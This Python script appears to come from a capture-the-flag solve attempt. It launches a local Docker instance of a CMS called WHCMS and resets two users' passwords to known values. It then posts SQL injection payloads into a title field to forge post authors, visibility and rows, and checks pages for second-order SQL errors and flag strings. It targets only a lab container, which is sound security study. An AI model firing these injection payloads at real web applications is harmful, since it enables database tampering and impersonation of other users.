#!/usr/bin/env python3
from __future__ import annotations

import contextlib
import hashlib
import http.cookiejar
import json
import os
import shutil
import signal
import socket
import sqlite3
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


ATTEMPT = Path(__file__).resolve().parent
CHAL = ATTEMPT.parents[1]
OUT = ATTEMPT / "second_order_sql_reuse_probe"
RUNTIME = OUT / "runtime"
SRC_RUNTIME = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
IMAGE = os.environ.get("WHCMS_IMAGE", "whcms-codex03-init:latest")
DOCKER_HOST = os.environ.get("DOCKER_HOST") or f"unix://{Path.home()}/.colima/default/docker.sock"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):  # type: ignore[override]
        return None


def docker_env() -> dict[str, str]:
    env = os.environ.copy()
    env["DOCKER_HOST"] = DOCKER_HOST
    return env


def free_port() -> int:
    with contextlib.closing(socket.socket(socket.AF_INET, socket.SOCK_STREAM)) as sock:
        sock.bind(("127.0.0.1", 0))
        return int(sock.getsockname()[1])


def sha256_hex(value: str) -> str:
    return hashlib.sha256(value.encode()).hexdigest()


def reset_runtime() -> None:
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "uploads", "run", "pkg-cache"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    for rel in [
        "data/whcms.sqlite",
        "data/admin-note.txt",
        "config/uov_meta.json",
        "config/uov_public.bin",
        "logs/uov-selftest.log",
        "run/uov_private.json",
        "run/signer_secret",
    ]:
        dst = RUNTIME / rel
        dst.parent.mkdir(parents=True, exist_ok=True)
        shutil.copy2(SRC_RUNTIME / rel, dst)
    db = sqlite3.connect(RUNTIME / "data" / "whcms.sqlite")
    try:
        db.execute("update users set password_hash=? where username='reader'", (sha256_hex("readerpw"),))
        db.execute("update users set password_hash=? where username='whale'", (sha256_hex("whalepw"),))
        db.commit()
    finally:
        db.close()


def start_stack(port: int) -> tuple[str, subprocess.Popen[bytes]]:
    OUT.mkdir(parents=True, exist_ok=True)
    name = f"whcms-codex10-sqlreuse-{os.getpid()}"
    sh = """
set -euo pipefail
chown -R whcms:whcms /app/data /app/config /app/logs /app/uploads /run/whcms /tmp/pkg-cache
gosu whcms /app/bin/whcms-signer &
SIGNER_PID=$!
trap 'kill "$SIGNER_PID" 2>/dev/null || true' EXIT
gosu whcms /app/bin/whcms-web
"""
    cmd = [
        "docker", "run", "--rm", "--name", name, "--platform", "linux/amd64",
        "-p", f"127.0.0.1:{port}:3000",
        "-e", "PKG_NATIVE_CACHE_PATH=/tmp/pkg-cache",
        "-v", f"{RUNTIME / 'data'}:/app/data",
        "-v", f"{RUNTIME / 'config'}:/app/config",
        "-v", f"{RUNTIME / 'logs'}:/app/logs",
        "-v", f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v", f"{RUNTIME / 'run'}:/run/whcms",
        "-v", f"{RUNTIME / 'pkg-cache'}:/tmp/pkg-cache",
        "--entrypoint", "/bin/bash", IMAGE, "-lc", sh,
    ]
    proc = subprocess.Popen(cmd, stdout=(OUT / "docker.stdout").open("wb"), stderr=(OUT / "docker.stderr").open("wb"), env=docker_env())
    return name, proc


def fetch(opener: urllib.request.OpenerDirector, base: str, path: str, *, data: dict[str, str] | None = None) -> dict:
    body = None
    headers = {}
    method = "GET"
    if data is not None:
        body = urllib.parse.urlencode(data, doseq=True).encode()
        headers["Content-Type"] = "application/x-www-form-urlencoded"
        method = "POST"
    try:
        resp = opener.open(urllib.request.Request(base + path, data=body, headers=headers, method=method), timeout=6)
    except urllib.error.HTTPError as err:
        resp = err
    text = resp.read().decode("utf-8", "replace")
    return {"status": getattr(resp, "code", None), "location": resp.headers.get("Location"), "body": text}


def wait_ready(proc: subprocess.Popen[bytes], port: int) -> None:
    base = f"http://127.0.0.1:{port}"
    opener = urllib.request.build_opener(NoRedirect)
    deadline = time.time() + 35
    last = None
    while time.time() < deadline:
        if proc.poll() is not None:
            raise RuntimeError(f"stack exited early rc={proc.returncode}")
        try:
            if fetch(opener, base, "/")["status"] == 200:
                return
        except Exception as exc:
            last = repr(exc)
        time.sleep(0.25)
    raise RuntimeError(f"stack not ready: {last}")


def login(base: str, username: str, password: str) -> tuple[urllib.request.OpenerDirector, dict]:
    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar), NoRedirect)
    resp = fetch(opener, base, f"/login?{urllib.parse.urlencode({'username': username, 'password': password})}")
    return opener, {k: resp[k] for k in resp if k != "body"}


def rows_for(tag: str) -> list[dict]:
    db = sqlite3.connect(RUNTIME / "data" / "whcms.sqlite")
    try:
        cols = ["id", "title", "body", "public", "author", "created_at"]
        return [
            dict(zip(cols, row))
            for row in db.execute(
                """
                select id,title,body,public,author,created_at from posts
                where title like ? or body like ? or author like ? or created_at like ?
                order by id
                """,
                (f"%{tag}%", f"%{tag}%", f"%{tag}%", f"%{tag}%"),
            )
        ]
    finally:
        db.close()


def page_facts(page: dict, tag: str) -> dict:
    text = page["body"]
    pos = text.find(tag)
    err_pos = min([p for p in [text.find("SQLITE"), text.find("Server error"), text.find("TypeError")] if p >= 0] or [-1])
    pos = pos if pos >= 0 else err_pos
    return {
        "status": page["status"],
        "location": page["location"],
        "has_tag": tag in text,
        "server_error": page["status"] == 500 or "Server error" in text,
        "sqlite_error": "SQLITE" in text.upper(),
        "flag_like": "NHNC{" in text,
        "snippet": text[max(0, pos - 220):pos + 520] if pos >= 0 else "",
    }


def main() -> int:
    tag = os.environ.get("WHCMS_SQLREUSE_TAG") or f"q{int(time.time()) % 1000}"
    # The title field is truncated by the app before concatenation. A stored
    # single quote is enough to trip any later unsafe SQL reuse, while staying
    # comfortably below that ceiling.
    expr = f"char(39)||'{tag}'"
    reset_runtime()
    port = free_port()
    name, proc = start_stack(port)
    base = f"http://127.0.0.1:{port}"
    report: dict = {"tag": tag, "expr": expr, "cases": [], "pages": {}}
    try:
        wait_ready(proc, port)
        reader, reader_login = login(base, "reader", "readerpw")
        whale, whale_login = login(base, "whale", "whalepw")
        report["reader_login"] = reader_login
        report["whale_login"] = whale_login
        cases = [
            ("body_quote_payload_public", f"x',{expr},1,'whale','d')--"),
            ("author_quote_payload_public", f"x','b',1,{expr},'d')--"),
            ("date_quote_payload_public", f"x','b',1,'whale',{expr})--"),
            ("body_quote_payload_private_reader", f"x',{expr},0,'reader','d')--"),
            ("title_quote_payload_second_row", f"x','b',1,'r','d'),({expr},'b',1,'whale','e')--"),
        ]
        for label, payload in cases:
            before = rows_for(tag)
            resp = fetch(reader, base, "/dashboard/posts", data={"title": payload, "text": "unused", "body": "unused"})
            after = rows_for(tag)
            report["cases"].append(
                {
                    "label": label,
                    "payload": payload,
                    "payload_len": len(payload),
                    "response": {k: resp[k] for k in resp if k != "body"},
                    "body_head": resp["body"][:300],
                    "new_rows": [row for row in after if row not in before],
                }
            )
        rows = rows_for(tag)
        report["rows"] = rows
        anon = urllib.request.build_opener(NoRedirect)
        targets: list[tuple[str, urllib.request.OpenerDirector, str]] = [
            ("anon_index", anon, "/"),
            ("reader_dashboard", reader, "/dashboard"),
            ("whale_dashboard", whale, "/dashboard"),
        ]
        for row in rows:
            targets.append((f"anon_post_{row['id']}", anon, f"/post/{row['id']}"))
        for label, opener, path in targets:
            report["pages"][label] = page_facts(fetch(opener, base, path), tag)
    finally:
        subprocess.run(["docker", "rm", "-f", name], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, env=docker_env())
        if proc.poll() is None:
            proc.send_signal(signal.SIGTERM)
            try:
                proc.wait(timeout=3)
            except subprocess.TimeoutExpired:
                proc.send_signal(signal.SIGKILL)
                proc.wait(timeout=3)

    logs = {}
    combined = ""
    for log_name in ["docker.stdout", "docker.stderr"]:
        p = OUT / log_name
        text = p.read_text(errors="replace") if p.exists() else ""
        combined += text
        logs[log_name] = {"len": len(text), "tail": text[-3000:], "has_sqlite": "SQLITE" in text.upper(), "has_tag": tag in text}
    report["logs"] = logs
    summary = {
        "tag": tag,
        "case_statuses": {c["label"]: c["response"]["status"] for c in report["cases"]},
        "case_new_row_counts": {c["label"]: len(c["new_rows"]) for c in report["cases"]},
        "rows": report["rows"],
        "page_errors": [label for label, page in report["pages"].items() if page["server_error"] or page["sqlite_error"]],
        "page_reflections": [label for label, page in report["pages"].items() if page["has_tag"]],
        "flag_like_pages": [label for label, page in report["pages"].items() if page["flag_like"]],
        "log_sqlite": "SQLITE" in combined.upper(),
        "log_tag": tag in combined,
    }
    (OUT / "report.json").write_text(json.dumps(report, indent=2) + "\n")
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    print(json.dumps(summary, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
